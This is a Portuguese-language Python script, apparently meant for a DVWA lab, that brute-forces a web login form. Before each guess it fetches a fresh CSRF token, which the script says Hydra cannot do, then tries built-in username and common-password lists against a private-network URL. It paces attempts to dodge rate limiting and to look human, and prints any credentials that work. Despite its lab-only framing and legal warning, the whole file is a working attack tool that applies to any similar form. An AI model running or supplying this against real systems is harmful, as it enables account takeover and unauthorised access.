#!/usr/bin/env python3
# arquivo: bruteforce_web.py  (renomeie este .txt para .py antes de rodar)
"""
bruteforce_web.py
-----------------
Teste de forca bruta DIDATICO contra um formulario web PROPRIO (laboratorio).

Por que existe: o Hydra `http-post-form` nao regenera o token CSRF a cada
requisicao. Este script faz exatamente o que o Hydra nao faz: pede o formulario,
extrai o token novo e o envia junto com a tentativa de login.

USO (somente em ambiente proprio/isolado, ex.: DVWA na VM de laboratorio):
    pip3 install requests beautifulsoup4 --break-system-packages
    python3 bruteforce_web.py

ATENCAO LEGAL: usar contra sistemas de terceiros sem autorizacao e crime
(Lei 12.737/2012). Rode apenas contra o seu laboratorio.
"""

import time
import requests
from bs4 import BeautifulSoup

# ----------------------------------------------------------------------
# CONFIGURACAO  ->  ajuste para o SEU formulario
# ----------------------------------------------------------------------
URL        = "http://192.168.56.104/login.php"   # endpoint que recebe o login
CAMPO_USER = "usuario"                            # nome do campo de usuario
CAMPO_PASS = "senha"                              # nome do campo de senha
CAMPO_CSRF = "csrf_token"                         # nome do campo do token (ou None)
TEXTO_ERRO = "invalido"                           # texto exibido quando FALHA

USUARIOS = ["admin", "user1", "joao", "teste"]
SENHAS   = ["admin123", "123456", "senha", "admin", "qwerty", "1234"]

PAUSA = 0.3   # segundos entre tentativas (evita rate limit e simula humano)


def extrair_token(html: str) -> str:
    """Procura o campo oculto do token CSRF no HTML do formulario."""
    if not CAMPO_CSRF:
        return ""
    soup = BeautifulSoup(html, "html.parser")
    campo = soup.find("input", {"name": CAMPO_CSRF})
    return campo["value"] if campo and campo.has_attr("value") else ""


def tentar(url: str) -> None:
    sess = requests.Session()
    tentativas = 0

    for usuario in USUARIOS:
        for senha in SENHAS:
            tentativas += 1

            # 1) buscar o formulario para obter um token NOVO (se houver)
            try:
                pagina = sess.get(url, timeout=10)
                token = extrair_token(pagina.text)
            except requests.RequestException as erro:
                print(f"[!] Falha ao acessar o formulario: {erro}")
                return

            dados = {CAMPO_USER: usuario, CAMPO_PASS: senha}
            if token:
                dados[CAMPO_CSRF] = token

            # 2) enviar a tentativa de login
            try:
                resposta = sess.post(url, data=dados, timeout=10)
            except requests.RequestException as erro:
                print(f"[!] Erro na tentativa {tentativas}: {erro}")
                continue

            # 3) o texto de erro sumiu? entao acertamos
            if TEXTO_ERRO.lower() not in resposta.text.lower():
                print(f"\n[+] SUCESSO -> usuario: {usuario}  |  senha: {senha}")
                print(f"    (tentativas realizadas: {tentativas})")
                return

            print(f"[-] {tentativas:03d}  {usuario}:{senha}")
            time.sleep(PAUSA)

    print(f"\n[i] Nenhuma credencial encontrada em {tentativas} tentativas.")
    print("    Dicas: verifique TEXTO_ERRO, os nomes dos campos e se ha bloqueio (rate limiting).")


if __name__ == "__main__":
    print("=" * 62)
    print(" Teste de forca bruta em formulario web - AMBIENTE PROPRIO")
    print(f" Alvo: {URL}")
    print("=" * 62)
    tentar(URL)
